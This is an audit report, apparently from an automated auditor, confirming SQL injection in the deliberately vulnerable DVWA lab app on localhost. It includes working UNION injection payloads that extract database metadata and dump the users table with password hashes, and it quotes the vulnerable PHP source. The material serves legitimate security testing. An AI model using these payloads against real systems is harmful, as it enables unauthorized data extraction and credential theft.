# H1 Independent Audit — SQL Injection at `/vulnerabilities/sqli/`

**Hypothesis:** The user-ID lookup field concatenates the `id` parameter into a SQL query without sanitization, enabling classic UNION-based SQL injection.  
**Class:** sqli  
**Location:** `vulnerabilities/sqli/`  
**Auditor method:** independent-subagent (raw HTTP only; no verifier evidence consulted)  
**Date:** 2026-08-02  
**Target:** http://localhost:4280 (security cookie = `low`)

## Setup (independent)

1. Obtained CSRF `user_token` from `GET /login.php`
2. `POST /login.php` with `username=admin`, `password=password`, `Login=Login`, and token → 302 to `index.php`
3. Session cookie `PHPSESSID=…` + `security=low`

## Success criteria (auditor-defined)

Finding is real only if:

1. A single-quote in `id` produces a backend SQL/MariaDB error (injection into a string-quoted query), **and**
2. A UNION SELECT payload of the auditor’s own design returns attacker-controlled data and/or database metadata in the page response.

Marker chosen by auditor (not reused from any prior test): `AUDIT_H1_MARKER_991773`.

## Tests executed

### 1. Baseline — legitimate lookup

```http
GET /vulnerabilities/sqli/?id=1&Submit=Submit
Cookie: PHPSESSID=…; security=low
```

**Observed (excerpt):**

```html
<pre>ID: 1<br />First name: admin<br />Surname: admin</pre>
```

### 2. Syntax-error probe

```http
GET /vulnerabilities/sqli/?id=%27&Submit=Submit
```

**Observed:**

```html
<pre>You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near ''''' at line 1</pre>
```

Confirms the `id` value is interpolated into a quoted SQL string and the error is reflected.

### 3. Column count via ORDER BY

```http
GET /vulnerabilities/sqli/?id=1'+ORDER+BY+1--+-&Submit=Submit  → First name present (OK)
GET /vulnerabilities/sqli/?id=1'+ORDER+BY+2--+-&Submit=Submit  → First name present (OK)
GET /vulnerabilities/sqli/?id=1'+ORDER+BY+3--+-&Submit=Submit  → "Unknown column" (fail)
```

Query returns **2** columns — matches a typical `SELECT first_name, last_name …` shape.

### 4. UNION injection with auditor marker + database name

```http
GET /vulnerabilities/sqli/
  ?id=1'+UNION+SELECT+'AUDIT_H1_MARKER_991773',database()--+-
  &Submit=Submit
```

**Observed (excerpt):**

```html
<pre>… First name: admin<br />Surname: admin</pre>
<pre>… First name: AUDIT_H1_MARKER_991773<br />Surname: dvwa</pre>
```

Attacker-controlled string and `database()` result (`dvwa`) both appear in the reflected result rows.

### 5. Metadata extraction (independent payload)

```http
GET /vulnerabilities/sqli/
  ?id=-1'+UNION+SELECT+user(),version()--+-
  &Submit=Submit
```

**Observed:**

```html
<pre>… First name: app@localhost<br />Surname: 10.1.26-MariaDB-0+deb9u1</pre>
```

(`id=-1` suppresses the real row so only the UNION row is shown.)

### 6. Data exfiltration — `users` table

```http
GET /vulnerabilities/sqli/
  ?id=-1'+UNION+SELECT+user,password+FROM+users--+-
  &Submit=Submit
```

**Observed usernames / password hashes returned in page body:**

| First name | Surname (MD5 hash) |
|------------|--------------------|
| admin      | 5f4dcc3b5aa765d61d8327deb882cf99 |
| gordonb    | e99a18c428cb38d5f260853678922e03 |
| 1337       | 8d3533d75ae2c3966d7e0d4fcc69216b |
| pablo      | 0d107d09f5bbe40cade3de5c71e9e9b7 |
| smithy     | 5f4dcc3b5aa765d61d8327deb882cf99 |

## Source corroboration (read-only clone, independent of verifier notes)

`targets/dvwa/vulnerabilities/sqli/source/low.php` (security level `low`):

```php
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
$result = mysqli_query($GLOBALS["___mysqli_ston"],  $query ) or die( '<pre>' . … mysqli_error … . '</pre>' );
```

`$id` is taken from the request and concatenated into the SQL string with no escaping or prepared statement on the low difficulty path.

## Verdict

**audited-confirmed**

Classic in-band UNION SQL injection is reproducibly present at `vulnerabilities/sqli/` under security level `low`. Independent probes demonstrated SQL error reflection, two-column UNION injection with a unique auditor marker, database metadata disclosure, and full `users` credential-hash dump.
